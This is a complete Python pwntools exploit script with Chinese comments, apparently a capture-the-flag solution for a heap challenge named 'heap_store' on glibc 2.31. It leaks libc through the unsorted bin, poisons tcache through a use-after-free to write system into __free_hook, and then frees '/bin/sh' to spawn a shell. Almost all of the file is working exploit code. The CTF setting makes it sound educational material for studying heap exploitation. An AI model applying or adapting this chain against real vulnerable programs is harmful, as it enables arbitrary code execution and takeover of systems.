#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Part 2: heap_store 题解 —— 完整 exploit

环境：Ubuntu 20.04 / glibc 2.31 (ptmalloc2 + tcache)

利用链（详见 report）：
  1) unsorted bin 泄露 libc：
     分配 0x500 大 chunk(> tcache 上限) -> free 进 unsorted bin ->
     UAF show 读出 fd(= main_arena + 0x60) -> 反推 libc_base。
  2) tcache poisoning（UAF）：
     free 两个 0x60 chunk 进 tcache -> UAF edit 篡改其 next 指针
     -> 连续两次 malloc 从 tcache 取出一个指向 __free_hook 的"伪 chunk"。
  3) 任意地址写 -> 控制流劫持：
     向 __free_hook 写 system 地址 -> free("/bin/sh") 触发 system("/bin/sh")。
"""

import os

from pwn import *

context.log_level = "info"
context.arch = "amd64"

# 优先使用打包的 glibc 2.31，保证符号偏移与运行环境一致、可复现
LIBC_PATH = "./libc/libc.so.6" if os.path.exists("./libc/libc.so.6") \
            else "/lib/x86_64-linux-gnu/libc.so.6"

# glibc 2.31 (Ubuntu 20.04) 中 unsorted bin 头 = main_arena + 0x60。
# main_arena 在 libc 内偏移 0x1ecb80（= __malloc_hook 0x1ecb70 + 0x10），
# 因此 unsorted bin 头偏移 = 0x1ecb80 + 0x60 = 0x1ecbe0。
UNSORTED_HEAD_OFFSET = 0x1ECBE0


def add(idx, size):
    p.sendlineafter(b"> ", b"1")
    p.sendlineafter(b"index: ", str(idx).encode())
    p.sendlineafter(b"size: ", str(size).encode())


def edit(idx, size, data):
    p.sendlineafter(b"> ", b"2")
    p.sendlineafter(b"index: ", str(idx).encode())
    p.sendlineafter(b"size: ", str(size).encode())
    p.sendafter(b"data: ", data)


def dele(idx):
    p.sendlineafter(b"> ", b"3")
    p.sendlineafter(b"index: ", str(idx).encode())


def show(idx, n=None):
    p.sendlineafter(b"> ", b"4")
    p.sendlineafter(b"index: ", str(idx).encode())
    if n is not None:
        return p.recv(n)
    return p.recvuntil(b"\n")


def main():
    libc = ELF(LIBC_PATH)

    # ---- Step 1: leak libc via unsorted bin ----
    add(0, 0x500)     # chunk0，free 后进 unsorted bin(0x510 > tcache 0x410)
    add(1, 0x20)      # 隔离 top chunk，防止合并
    dele(0)           # chunk0 -> unsorted bin
    leak = u64(show(0, 8).ljust(8, b"\x00"))   # fd = main_arena + 0x60
    libc_base = leak - UNSORTED_HEAD_OFFSET
    free_hook = libc_base + libc.symbols["__free_hook"]
    system = libc_base + libc.symbols["system"]
    log.info("leak      = %#x", leak)
    log.info("libc_base = %#x", libc_base)
    log.info("__free_hook = %#x", free_hook)
    log.info("system    = %#x", system)

    # ---- Step 2: tcache poisoning (UAF) -> chunk at __free_hook ----
    add(2, 0x60)      # A
    add(3, 0x60)      # B
    dele(2)           # tcache[0x70]: A  (count=1)
    dele(3)           # tcache[0x70]: B -> A (count=2)
    edit(3, 8, p64(free_hook))   # UAF：B->next = __free_hook
    add(4, 0x60)      # 取出 B (count=1)
    add(5, 0x60)      # 取出伪 chunk -> __free_hook (count=0)
    edit(5, 8, p64(system))      # __free_hook = system

    # ---- Step 3: trigger ----
    add(6, 0x20)
    edit(6, 8, b"/bin/sh\x00")
    dele(6)           # free -> __free_hook("/bin/sh") == system("/bin/sh")

    p.interactive()   # got shell


if __name__ == "__main__":
    p = process("./challenge")
    main()
